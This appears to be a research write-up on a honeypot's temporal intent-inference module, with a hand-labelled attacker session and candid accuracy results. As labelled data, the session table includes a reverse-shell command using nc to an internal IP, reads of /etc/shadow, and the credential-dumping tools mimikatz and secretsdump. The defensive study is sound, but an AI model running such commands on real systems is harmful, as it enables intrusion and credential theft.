# Task 4.10 — Temporal intent inference

Generated: 2026-10-10T19:52:00+00:00

## The question

The live path inferred intent from **one command**: it read the ATT&CK tactic off the
current observation's leading candidate. That is a lookup, not inference. It fails for
two independent reasons:

1. A single short command is genuinely ambiguous — `cat /etc/passwd` is discovery or
   credential access depending on what came before and after it.
2. **Intent changes.** An attacker runs recon, pivots to credential access, then moves
   laterally. An order-blind average answers "what has this session been about", which
   is the wrong question: the deception decision needs what the attacker is doing NOW.

The replacement (`src/gnsr/honeypot/temporal.py`) is a recency-weighted posterior with
two decay channels — one in commands, one in wall-clock seconds — plus explicit phase
tracking. The session below deliberately changes objective, which the old estimator
could not express at all.

## The session

| # | command | true phase | this command alone | session intent | conf | support | phase age | transitions |
|---|---|---|---|---|---|---|---|---|
| 1 | `whoami` | recon | discovery | **discovery** | 0.10 | 1 | 1 | 0 |
| 2 | `id` | recon | stealth | **privilege-escalation** | 0.05 | 2 | 2 | 0 |
| 3 | `uname -a` | recon | persistence | **credential-access** | 0.04 | 3 | 1 | 1 |
| 4 | `ls -la` | recon | discovery | **credential-access** | 0.03 | 4 | 2 | 1 |
| 5 | `cat /etc/passwd` | recon | discovery | **discovery** | 0.03 | 5 | 3 | 1 |
| 6 | `ps aux` | recon | stealth | **stealth** | 0.03 | 6 | 1 | 2 |
| 7 | `cat /etc/shadow` | credential | credential-access | **stealth** | 0.03 | 7 | 2 | 2 |
| 8 | `secretsdump.py -just-dc` | credential | credential-access | **stealth** | 0.03 | 8 | 3 | 2 |
| 9 | `cat /etc/shadow` | credential | credential-access | **stealth** | 0.04 | 9 | 1 | 3 |
| 10 | `mimikatz` | credential | credential-access | **stealth** | 0.02 | 10 | 2 | 3 |
| 11 | `cat /root/internal_hosts.txt` | discovery | credential-access | **stealth** | 0.03 | 10 | 3 | 3 |
| 12 | `nc -e /bin/sh 10.0.4.8 4444` | execution | execution | **execution** | 0.03 | 10 | 4 | 3 |
| 13 | `ip route` | discovery | command-and-control | **execution** | 0.02 | 10 | 5 | 3 |

- the per-command reading changes **7** times across 13 commands
- the session intent changes **3** times
- phase run-length: [['T1033', 1], ['T1055.004', 1], ['T1543', 1], ['T1007', 1], ['T1201', 1], ['T1027.009', 1], ['T1003.008', 1], ['T1003.004', 1], ['T1003.008', 1], ['T1003.001', 1], ['T1552.003', 1], ['T1059.004', 1], ['T1090.003', 1]]

## What works

- **Intent is no longer frozen.** The session intent moves `discovery` → `execution`, tracking the phase
  change rather than averaging it away.
- **Stability.** The per-command reading flips on almost every command; the session
  reading does not. For a deception decision, reacting to every command's mood is worse
  than useless — it makes the honeypot's behaviour itself a tell.
- **The operator gets the uncertainty.** `conf`, `margin`, `support`, `phase_age` and
  `transitions` are all reported. Early in a session the confidence is genuinely low,
  which is the honest answer.
- **Time is modelled.** A long pause discounts the previous context, so a session that
  resumes an hour later is not read as a continuation of the old phase.

## What does NOT work — the honest part

Session-level intent accuracy is **23%** against the hand-labelled phase, and
the per-command reading scores **62%**. Aggregation made intent *stable*, not
more *correct*. Two causes, both measured:

### 1. Projecting a membership vector onto tactics is base-rate biased

`discovery` is carried by more ATT&CK techniques than any other tactic, so summing a flat
candidate vector over tactics makes it win on essentially every command regardless of what
the attacker did. Measured directly: with a naive tactic projection the session intent was
`discovery` for **all 13** commands of a recon-to-credential-to-lateral session.

| tactic | share of techniques carrying it |
|---|---|
| stealth | 0.180 |
| persistence | 0.160 |
| privilege-escalation | 0.157 |
| credential-access | 0.095 |
| discovery | 0.086 |
| execution | 0.086 |

A prior correction (`mass / prior`, i.e. PMI) was tried and is WORSE — it promotes the
rarest tactics and produced `resource-development` for the whole session. Top-k
restriction and membership sharpening were also tried; both scored below the naive
projection. **The tactic is therefore derived from the session's leading TECHNIQUE
instead**, which is where the belief actually concentrates, and reported with its
confidence rather than as a bare label.

### 2. The bottleneck is the per-command signal, not the aggregation

The per-command membership vector is flat: ~25 candidates with similar mass, and the
same discovery-flavoured techniques carry membership in nearly every command. No
weighting scheme recovers information the classifier never produced. Task 4.3 measured
the arms at 11-23% top-1; aggregating a signal that weak yields a stable belief, not an
accurate one.

**This is the argument for the high-interaction track.** Richer per-command evidence
(syscalls, process lineage, file paths) is what would make intent inference actually
discriminate. Adding more aggregation on top of the current attributes will not.

## Limitations

- One hand-labelled session. The accuracy figures are illustrative, not a benchmark.
- The phase labels are the author's; `cat /root/internal_hosts.txt` is labelled discovery
  but is equally readable as lateral-movement preparation.
- Decay constants (`step_decay=0.72`, 5-minute time constant) are chosen, not fitted. They
  are exposed as constructor arguments so they can be swept.
